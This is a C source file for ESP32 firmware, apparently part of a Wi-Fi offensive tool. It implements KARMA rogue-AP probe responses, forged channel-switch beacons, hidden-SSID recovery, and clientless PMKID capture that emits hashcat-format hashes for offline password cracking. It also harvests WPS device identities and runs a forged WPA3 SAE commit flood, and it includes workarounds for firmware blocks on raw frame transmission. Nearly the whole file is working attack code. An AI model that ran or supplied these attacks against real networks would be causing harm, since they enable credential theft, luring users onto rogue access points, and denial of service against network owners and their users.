/*
 * wifi_advanced.c — probe harvesting, KARMA, CSA herding, hidden-SSID
 * recovery, clientless PMKID and WPS M1 identity capture.
 */
#include "wifi_advanced.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"
#include "spyscan_out.h"
#include <ctype.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

static inline uint32_t now_ms(void) {
  return (uint32_t)(esp_timer_get_time() / 1000);
}

/* ---------------- probe harvest / KARMA ---------------- */
#define SSID_SLOTS 24
typedef struct {
  uint8_t ssid[33];
  uint8_t len;
  uint32_t last;
} ssid_rec_t;
static ssid_rec_t s_seen[SSID_SLOTS];
volatile bool s_karma = false;

void karma_on(bool on) { s_karma = on; }

static void ssid_remember(const uint8_t *ssid, uint8_t len, uint32_t t) {
  if (!len || len > 32)
    return;
  ssid_rec_t *slot = NULL;
  for (int i = 0; i < SSID_SLOTS; i++) {
    if (s_seen[i].len && s_seen[i].len == len &&
        !memcmp(s_seen[i].ssid, ssid, len)) {
      s_seen[i].last = t;
      return;
    }
    if (!s_seen[i].len && !slot)
      slot = &s_seen[i];
  }
  if (!slot) {
    slot = &s_seen[0];
    for (int i = 1; i < SSID_SLOTS; i++)
      if (s_seen[i].last < slot->last)
        slot = &s_seen[i];
  }
  memcpy(slot->ssid, ssid, len);
  slot->len = len;
  slot->last = t;
  sc_out("Y,%lu,%.*s,seen\n", (unsigned long)t, len, ssid);
}

static uint16_t build_probe_resp(uint8_t *f, const uint8_t *da,
                                 const uint8_t *bssid, const uint8_t *ssid,
                                 uint8_t slen, uint8_t ch) {
  uint8_t *p = f;
  memset(f, 0, 160);
  *p++ = 0x50;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memcpy(p, da, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0, 8);
  p += 8;
  *p++ = 0x64;
  *p++ = 0x00;
  *p++ = 0x31;
  *p++ = 0x04;
  *p++ = 0x00;
  *p++ = slen;
  memcpy(p, ssid, slen);
  p += slen;
  *p++ = 0x01;
  *p++ = 0x04;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x03;
  *p++ = 0x01;
  *p++ = ch;
  return (uint16_t)(p - f) + 4;
}

void karma_probe(const uint8_t *h, uint16_t len, uint8_t ch, uint32_t t) {
  if (len < 26)
    return;
  uint16_t off = 24;
  while (off + 2 <= len) {
    uint8_t id = h[off], tl = h[off + 1];
    if (off + 2 + tl > len)
      break;
    if (id == 0x00) {
      ssid_remember(h + off + 2, tl, t);
      if (s_karma && tl) {
        uint8_t f[160];
        uint8_t bssid[6] = {0x02,
                            0x1A,
                            0x7B,
                            (uint8_t)(h[10] ^ 0xA5),
                            (uint8_t)(h[11] ^ 0x5A),
                            (uint8_t)(h[12] ^ 0x3C)};
        uint16_t n = build_probe_resp(f, h + 10, bssid, h + off + 2, tl, ch);
        esp_err_t pe = esp_wifi_80211_tx(WIFI_IF_STA, f, n, false);
        sc_tx_log("probe_resp", (int)pe);
        sc_out("Y,%lu,%.*s,answered\n", (unsigned long)t, tl, h + off + 2);
      }
      return;
    }
    off += 2 + tl;
  }
}

/* ---------------- CSA ---------------- */
void csa_herd(const uint8_t *bssid, uint8_t new_ch, uint8_t count) {
  if (!count)
    count = 12;
  uint8_t f[128];
  for (uint8_t i = 0; i < count; i++) {
    uint8_t *p = f;
    memset(f, 0, sizeof f);
    *p++ = 0x80;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x00;
    memset(p, 0xFF, 6);
    p += 6;
    memcpy(p, bssid, 6);
    p += 6;
    memcpy(p, bssid, 6);
    p += 6;
    *p++ = 0x00;
    *p++ = 0x00;
    memset(p, 0, 8);
    p += 8;
    *p++ = 0x64;
    *p++ = 0x00;
    *p++ = 0x11;
    *p++ = 0x04;
    *p++ = 0x00;
    *p++ = 0x00;
    *p++ = 0x25;
    *p++ = 0x03;
    *p++ = 0x01;
    *p++ = new_ch;
    *p++ = (uint8_t)(count - i);
    *p++ = 0x03;
    *p++ = 0x01;
    *p++ = new_ch;
    esp_err_t ce = esp_wifi_80211_tx(WIFI_IF_STA, f, (uint16_t)(p - f) + 4, false);
    if (i == 0 || ce != ESP_OK) sc_tx_log("csa", (int)ce);
    vTaskDelay(pdMS_TO_TICKS(20));
  }
  sc_out("Y,%lu,csa,%u,%u\n", (unsigned long)now_ms(), new_ch, count);
}

/* ---------------- hidden SSID ---------------- */
static volatile bool s_hunt = false;
void hunt_on(bool on) { s_hunt = on; }

void hunt_frame(const uint8_t *h, uint16_t len, uint8_t subtype, uint32_t t) {
  if (!s_hunt)
    return;
  uint16_t off;
  const uint8_t *bssid;

  if (subtype == 0x50) {
    off = 36;
    bssid = h + 16;
  } else if (subtype == 0x00 || subtype == 0x20) {
    off = 28;
    bssid = h + 4;
  } else
    return;

  if (len <= off + 2 || h[off] != 0x00)
    return;
  uint8_t sl = h[off + 1];
  if (!sl || sl > 32 || off + 2 + sl > len)
    return;

  char safe[33];
  memcpy(safe, h + off + 2, sl);
  safe[sl] = 0;
  for (uint8_t i = 0; i < sl; i++)
    if (!isprint((unsigned char)safe[i]) || safe[i] == ',')
      safe[i] = '_';

  sc_out("Z,%lu,%02x:%02x:%02x:%02x:%02x:%02x,%s,%s\n", (unsigned long)t,
         bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5], safe,
         subtype == 0x50 ? "probe_resp" : "assoc");
}

/* ---------------- PMKID ---------------- */
static uint8_t s_ssid[33];
static uint8_t s_ssid_len = 0;

void pmkid_cache_ssid(const uint8_t *ssid, uint8_t slen) {
  if (!ssid || slen > 32)
    return;
  memcpy(s_ssid, ssid, slen);
  s_ssid_len = slen;
}

esp_err_t pmkid_probe(const uint8_t *bssid, uint8_t ch) {
  if (!s_ssid_len)
    return ESP_ERR_INVALID_STATE;

  uint8_t sta[6];
  for (int i = 0; i < 6; i++)
    sta[i] = esp_random() & 0xFF;
  sta[0] = (uint8_t)((sta[0] & 0xFC) | 0x02);

  uint8_t f[192];
  uint8_t *p;

  p = f;
  *p++ = 0xB0;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memcpy(p, bssid, 6);
  p += 6;
  memcpy(p, sta, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x01;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  esp_err_t ae = esp_wifi_80211_tx(WIFI_IF_STA, f, (uint16_t)(p - f) + 4, false);
  sc_tx_log("pmkid_auth", (int)ae);
  vTaskDelay(pdMS_TO_TICKS(8));

  p = f;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memcpy(p, bssid, 6);
  p += 6;
  memcpy(p, sta, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x11;
  *p++ = 0x04;
  *p++ = 0x0A;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = s_ssid_len;
  memcpy(p, s_ssid, s_ssid_len);
  p += s_ssid_len;
  *p++ = 0x01;
  *p++ = 0x04;
  *p++ = 0x82;
  *p++ = 0x84;
  *p++ = 0x8B;
  *p++ = 0x96;
  *p++ = 0x30;
  *p++ = 0x24;
  *p++ = 0x01;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x0F;
  *p++ = 0xAC;
  *p++ = 0x04;
  *p++ = 0x01;
  *p++ = 0x00;
  *p++ = 0x0F;
  *p++ = 0xAC;
  *p++ = 0x04;
  *p++ = 0x01;
  *p++ = 0x00;
  *p++ = 0x0F;
  *p++ = 0xAC;
  *p++ = 0x02;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x01;
  *p++ = 0x00;
  for (int i = 0; i < 16; i++)
    *p++ = 0xFF;
  esp_err_t tx_err =
      esp_wifi_80211_tx(WIFI_IF_STA, f, (uint16_t)(p - f) + 4, false);
  sc_tx_log("pmkid_assoc", (int)tx_err);
  if (tx_err != ESP_OK) {
    /* ESP-IDF v6.1 blocks raw 0xB0/0x00 TX; use real STA association with a
       dummy PSK so the target AP transmits EAPOL M1 containing the PMKID. */
    wifi_config_t sc = {0};
    memcpy(sc.sta.ssid, s_ssid, s_ssid_len);
    memcpy(sc.sta.bssid, bssid, 6);
    sc.sta.bssid_set = true;
    sc.sta.channel = ch;
    strcpy((char *)sc.sta.password, "00000000");
    esp_wifi_disconnect();
    esp_wifi_set_config(WIFI_IF_STA, &sc);
    esp_wifi_connect();
  }

  sc_out("I,%lu,pmkid_probe,%02x:%02x:%02x:%02x:%02x:%02x,%u\n",
         (unsigned long)now_ms(), sta[0], sta[1], sta[2], sta[3], sta[4],
         sta[5], ch);
  return ESP_OK;
}

void pmkid_extract(const uint8_t *bssid, const uint8_t *sta, const uint8_t *eap,
                   uint16_t len) {
  if (len < 99)
    return;
  uint16_t kd = ((uint16_t)eap[97] << 8) | eap[98];
  if (!kd || 99 + kd > len)
    return;
  const uint8_t *p = eap + 99, *end = p + kd;

  while (p + 6 <= end) {
    if (p[0] == 0xDD && p[1] == 0x14 && p[2] == 0x00 && p[3] == 0x0F &&
        p[4] == 0xAC && p[5] == 0x04) {
      const uint8_t *k = p + 6;
      char hx[33], ss[65] = {0};
      for (int i = 0; i < 16; i++)
        sprintf(hx + i * 2, "%02x", k[i]);
      hx[32] = 0;
      for (uint8_t i = 0; i < s_ssid_len; i++)
        sprintf(ss + i * 2, "%02x", s_ssid[i]);
      sc_out("J,%lu,WPA*01*%s*%02x%02x%02x%02x%02x%02x*"
             "%02x%02x%02x%02x%02x%02x*%s***\n",
             (unsigned long)now_ms(), hx, bssid[0], bssid[1], bssid[2],
             bssid[3], bssid[4], bssid[5], sta[0], sta[1], sta[2], sta[3],
             sta[4], sta[5], ss);
      return;
    }
    p += 2 + p[1];
  }
}

/* ---------------- WPS M1 identity ---------------- */
void wps_m1_identity(const uint8_t *eap, uint16_t len, const uint8_t *bssid,
                     const uint8_t *sta) {
  if (len < 20)
    return;
  uint16_t kd = ((uint16_t)eap[11] << 8) | eap[12];
  if (!kd || 13 + kd > len)
    return;
  const uint8_t *p = eap + 13, *end = p + kd;
  char dev[32] = {0}, mod[32] = {0}, mfr[32] = {0}, ser[32] = {0};

  while (p + 4 <= end) {
    uint16_t type = ((uint16_t)p[0] << 8) | p[1];
    uint16_t alen = ((uint16_t)p[2] << 8) | p[3];
    p += 4;
    if (p + alen > end)
      break;
    char *dst = NULL;
    size_t cap = 0;
    if (type == 0x1011) {
      dst = dev;
      cap = sizeof dev;
    } else if (type == 0x1021) {
      dst = mod;
      cap = sizeof mod;
    } else if (type == 0x1023) {
      dst = mfr;
      cap = sizeof mfr;
    } else if (type == 0x1042) {
      dst = ser;
      cap = sizeof ser;
    }
    if (dst && alen < cap) {
      memcpy(dst, p, alen);
      for (uint16_t i = 0; i < alen; i++)
        if (!isprint((unsigned char)dst[i]) || dst[i] == ',' || dst[i] == ' ')
          dst[i] = '_';
    }
    p += alen;
  }
  if (!dev[0] && !mod[0] && !mfr[0] && !ser[0])
    return;
  sc_out("U,%lu,%02x:%02x:%02x:%02x:%02x:%02x,%02x:%02x:%02x:%02x:%02x:%02x,"
         "dev=%s,mod=%s,mfr=%s,ser=%s\n",
         (unsigned long)now_ms(), bssid[0], bssid[1], bssid[2], bssid[3],
         bssid[4], bssid[5], sta[0], sta[1], sta[2], sta[3], sta[4], sta[5],
         dev[0] ? dev : "_", mod[0] ? mod : "_", mfr[0] ? mfr : "_",
         ser[0] ? ser : "_");
}

/* ---------------- M27: SAE commit flood ---------------- */
static volatile bool s_sae_active = false;
static uint8_t s_sae_target[6] = {0};
static volatile uint32_t s_sae_resp = 0;

void sae_note_auth(const uint8_t *bssid, const uint8_t *h, uint16_t len) {
  if (!s_sae_active || !bssid || !h || len < 30)
    return;
  if (memcmp(bssid, s_sae_target, 6) != 0)
    return;
  uint16_t algo = (uint16_t)h[24] | ((uint16_t)h[25] << 8);
  if (algo == 3) {
    s_sae_resp++;
  }
}

void sae_flood(const uint8_t *bssid, uint8_t ch, uint16_t count) {
  if (!bssid)
    return;
  if (count < 5)
    count = 20;
  if (count > 200)
    count = 200;

  memcpy(s_sae_target, bssid, 6);
  s_sae_resp = 0;
  s_sae_active = true;
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

  /* Forged 802.11 Authentication (0xB0): algo=3 (SAE), seq=1, status=0,
     group=19 (0x0013), 32B scalar + 64B element. */
  uint8_t f[24 + 8 + 96 + 4] = {0};
  f[0] = 0xB0;
  memcpy(f + 4, bssid, 6);
  memcpy(f + 16, bssid, 6);
  f[24] = 0x03; f[25] = 0x00; /* algo 3 = SAE */
  f[26] = 0x01; f[27] = 0x00; /* seq 1 = Commit */
  f[28] = 0x00; f[29] = 0x00; /* status 0 */
  f[30] = 0x13; f[31] = 0x00; /* group 19 */

  bool raw_ok = true;
  for (uint16_t i = 0; i < count; i++) {
    uint8_t sta[6];
    esp_fill_random(sta, 6);
    sta[0] = (uint8_t)((sta[0] & 0xFC) | 0x02);
    memcpy(f + 10, sta, 6);
    esp_fill_random(f + 32, 96); /* random scalar + element */
    if (raw_ok) {
      esp_err_t se = esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false);
      if (i == 0 || se != ESP_OK) sc_tx_log("sae", (int)se);
      if (se != ESP_OK) {
        raw_ok = false;
      }
    }
    if (!raw_ok && s_ssid_len > 0) {
      /* ESP-IDF v6.1 blocks raw 0xB0 TX; drive real SAE Commit frames via
         WIFI_IF_STA WPA3-SAE connection attempts. */
      wifi_config_t sc = {0};
      memcpy(sc.sta.ssid, s_ssid, s_ssid_len);
      memcpy(sc.sta.bssid, bssid, 6);
      sc.sta.bssid_set = true;
      sc.sta.channel = ch;
      sc.sta.threshold.authmode = WIFI_AUTH_WPA3_PSK;
      sc.sta.sae_pwe_h2e = WPA3_SAE_PWE_BOTH;
      strcpy((char *)sc.sta.password, "sae_flood_probe");
      esp_wifi_disconnect();
      esp_wifi_set_config(WIFI_IF_STA, &sc);
      esp_wifi_connect();
      vTaskDelay(pdMS_TO_TICKS(250));
      if (s_sae_resp >= 5 && i >= 6)
        break;
    } else {
      vTaskDelay(pdMS_TO_TICKS(10));
    }
  }
  esp_wifi_disconnect();
  vTaskDelay(pdMS_TO_TICKS(100));
  s_sae_active = false;
  sc_out("Y,%lu,sae,%02x:%02x:%02x:%02x:%02x:%02x,resp=%lu\n",
         (unsigned long)now_ms(), bssid[0], bssid[1], bssid[2], bssid[3],
         bssid[4], bssid[5], (unsigned long)s_sae_resp);
}